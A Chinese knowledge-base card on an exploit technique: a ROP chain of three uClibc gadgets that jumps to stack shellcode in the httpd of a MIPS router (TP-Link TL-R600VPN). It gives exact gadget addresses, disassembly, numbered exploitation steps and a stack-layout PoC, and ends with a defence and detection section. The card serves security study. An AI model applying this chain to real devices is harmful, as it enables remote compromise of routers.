---
id: binary-pwn-rop-mips-uclibc-gadget-stack-address-a1-jump
title: MIPS uClibc 0.9.30 ret2libc 式 gadget 链：lw $ra,0x18($sp) 弹栈 → addiu $a1,$sp,0x18 取栈地址 → move $t9,$a1; jr $t9 跳到栈上 stub（无需泄露栈地址）
type: scenario
domain: binary
path: binary/pwn/rop
technique: mips-uclibc-gadget-a1-stack-address-stack-jump
tags:
- pwn
- mips
- uclibc
- gadget
- rop
- stack-overflow
- stack-pointer
- shellcode
- ret2libc
- firmware
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1375
  verified_at: '2026-12-18T19:30:13+08:00'
  notes: 已对照原文三段 gadget 反汇编（0x2fc84/0x155b0/0x172fc）与偏移推导（S1=S0+0x20、$a1=S1+0x18、gadget3 取自 S1+0x50）核对；已删除原文未提及的 $gp 无效崩溃一句（staging 草稿同步）；dedup 仅自身重复
url: /docs/binary/pwn/rop/binary-pwn-rop-mips-uclibc-gadget-stack-address-a1-jump/
draft: false
kb_aliases:
- uClibc MIPS gadget 链
- MIPS 取栈地址 gadget
- move t9 a1 jr t9
- addiu a1 sp 0x18
- uClibc 0x2fc84
- uClibc 0x155b0
- uClibc 0x172fc
---

## 一句话结论

在 MIPS 固件（动态链接 libuClibc 0.9.30 的 httpd）的栈溢出里，只能控制保存的寄存器/`$ra` 而不知道栈绝对地址时，可用 libuClibc 内三段固定偏移 gadget 组成 ret2libc 式链：`+0x2fc84` 的 `lw $ra,0x18($sp); jr $ra; addiu $sp,0x20` 弹栈；`+0x155b0` 的 `addiu $a1,$sp,0x18; lw $gp,0x10($sp); sltiu $v0,1; lw $ra,0x50($sp); jr $ra; addiu $sp,0x58` 把**当前栈的相对地址**算进 `$a1`；`+0x172fc` 的 `move $t9,$a1; move $a1,$a2; sw $v0,0x4c($a0); jr $t9; addiu $a0,0x4c` 跳到 `$a1`——即落回 gadget2 刚算出的那个栈地址，在按固定相对偏移放好的 stub 处执行。

## 原理

- **溢出只给寄存器槽**：httpd 的 `httpGetMimeTypeByFileName` 尾声从栈恢复 `$ra/$s4/$s3/$s2/$s1/$s0` 后 `jr $ra`，攻击者能写这些槽，但栈的绝对地址未知（即使栈可执行也无法直接跳过去）。
- **uClibc 基址固定**：`/proc/<pid>/maps` 中 `libuClibc-0.9.30.so` 的可执行段在 0x2aaee000 起，gadget 绝对地址 = 0x2aaee000 + 偏移，得 0x2ab1dc84、0x2ab035b0、0x2ab052fc。
- **gadget1（uClibc+0x2fc84）**：

```
lw      $ra, 0x20+var_8($sp)   ; var_8=-8 → lw $ra, 0x18($sp)
jr      $ra
addiu   $sp, 0x20              ; 延迟槽
```

作用：把 `$sp` 抬高 0x20 并从 `$sp+0x18` 弹出下一跳（原文：让堆栈指针递增 0x20 越过前面的 memcpy stub 区）。

- **gadget2（uClibc+0x155b0）**：

```
addiu   $a1, $sp, 0x58+var_40  ; var_40=-0x40 → $a1 = $sp + 0x18
lw      $gp, 0x58+var_48($sp)  ; var_48=-0x48 → lw $gp, 0x10($sp)
sltiu   $v0, 1
lw      $ra, 0x58+var_8($sp)   ; var_8=-8 → lw $ra, 0x50($sp)
jr      $ra
addiu   $sp, 0x58
```

作用：**用相对寻址把栈指针当前值放进 `$a1`**（无需知道栈的绝对地址）；顺带从 `$sp+0x10` 重新装载 `$gp`（该槽要填有效值，供后续 PIC 库代码使用）、从 `$sp+0x50` 弹下一跳并 `$sp += 0x58`。

- **gadget3（uClibc+0x172fc）**：

```
move    $t9, $a1
move    $a1, $a2
sw      $v0, 0x4C($a0)
jr      $t9
addiu   $a0, 0x4C               ; 延迟槽
```

作用：`jr $t9` 且 `$t9=$a1` → 跳到 gadget2 算出的栈地址（stub 入口）。中间 `sw $v0,0x4c($a0)` 是一次写，需 `$a0` 指向可写地址（原文环境直接可用）。

- **偏移推导**：IDA 帧变量 `var_8=-8`、`var_40=-0x40`、`var_48=-0x48`。设 gadget1 执行时 `$sp = S0`：`$ra` 从 `S0+0x18` 取到 gadget2 绝对地址，进入 gadget2 时 `S1 = S0+0x20`；gadget2 置 `$a1 = S1+0x18`、从 `S1+0x50` 取 gadget3、进入 gadget3 时 `$sp = S1+0x58`——stub 就放在 `S1+0x18`（在溢出缓冲内，见 PoC 布局）。
- **坏字节**：在 toUpper/strcmp 过滤的溢出路径上，三个绝对地址字节为 `2a b1 dc 84`、`2a b0 35 b0`、`2a b0 52 fc`，均不含 0x00 与 0x61-0x7a，可直接写入过滤后的拷贝流。

## 触发条件

- MIPS32 设备（非 PIE 或已知 libuClibc 0.9.30 基址）存在可覆盖 `$ra` 的栈溢出；栈可执行（本例 `[stack]` rwxp）。
- 溢出内容要穿过 `toUpper`/`strcmp` 类过滤时，地址需避开坏字符（本例 uClibc 基址 0x2aaee000 恰好满足）。
- 需要在栈上放一段 stub/shellcode，并知道它相对 `$sp` 的固定偏移。

## 利用步骤

1. 从 `/proc/<pid>/maps` 或静态固件分析取 libuClibc 基址（原文 0x2aaee000），加偏移 0x2fc84 / 0x155b0 / 0x172fc 得绝对地址。
2. 按溢出函数栈帧计算三个 gadget 对应栈槽在 payload 中的偏移（以函数尾声 `jr $ra` 时的 `$sp` 或缓冲区起点为基准）。
3. 按下面的布局填栈：被覆盖的 `$ra` = gadget1；`S0+0x18` = gadget2；`S0+0x30` = 有效 `$gp`；`S0+0x70` = gadget3；`S0+0x38` = 栈上 stub。
4. 发送请求/数据触发函数返回。
5. 执行流：`jr $ra` → gadget1 → gadget2（`$a1`=栈地址）→ gadget3 → `jr $t9` 跳到 stub，开始执行栈上的 stub/shellcode。

## PoC

原文无完整脚本；按原文 gadget 反汇编得到的栈布局（设 gadget1 入口时 `$sp = S0`，`S0` 相对溢出缓冲的偏移按目标栈帧实测；按目标端序打包）：

```
# 原溢出槽上的 saved $ra = base + 0x2fc84（gadget1）
S0 + 0x18 : p32(base + 0x155b0)   # gadget1 的 lw $ra,0x18($sp)
S0 + 0x30 : 有效 $gp 值            # gadget2 的 lw $gp,0x10($sp)（S1=S0+0x20）
S0 + 0x70 : p32(base + 0x172fc)   # gadget2 的 lw $ra,0x50($sp)（S1+0x50）
S0 + 0x38 : stub / shellcode      # gadget2 算出 $a1 = S1+0x18 = S0+0x38，gadget3 跳到这里
# base = 0x2aaee000（libuClibc-0.9.30.so 可执行段基址）
```

## 变体与关联

- 同一手法（`addiu $a1,$sp,imm` 把栈地址装进 `$a1` 再跳栈）的其他 gadget 与场景：[[binary-pwn-rop-mips-stackfinder-a1-stack-arg-do-system]]（mipsrop.stackfinders 在静态程序里找同类）、[[binary-pwn-rop-mips-fp-a2-gadget-stack-shellcode]]（`addiu $a2,$sp,imm; jalr $fp` + `move $t9,$a2; jalr $a2` 版本）。
- 使用本卡的完整链：[[iot-tplink-tl-r600vpn-httpd-fs-mimetype-backward-scan-stack-overflow-rce]]、[[iot-tplink-tl-r600vpn-httpd-toupper-filter-bypass-memcpy-stub]]、[[binary-pwn-mips-lexra-null-free-connectback-shellcode]]。
- 变体：按实际帧把 `var_40` 换成目标版本的偏移；gadget3 可换其他 `move $t9,$a1; jalr $t9` 型；若后续不调用 PIC 库函数，`$gp` 槽可留空。

## 检测与防御

- 防御：开启 ASLR/PIE 使库基址不可预测；NX 关栈执行 + 栈 canary；升级固件移除越界写；裁剪/重编译 libc 消除此类 gadget。
- 检测：httpd 崩溃回溯 `$ra` 落在 libuClibc 段内且 `$a1` 近似栈地址；设备出站回连；请求含全大写字符组成的长串（过滤路径特征）。
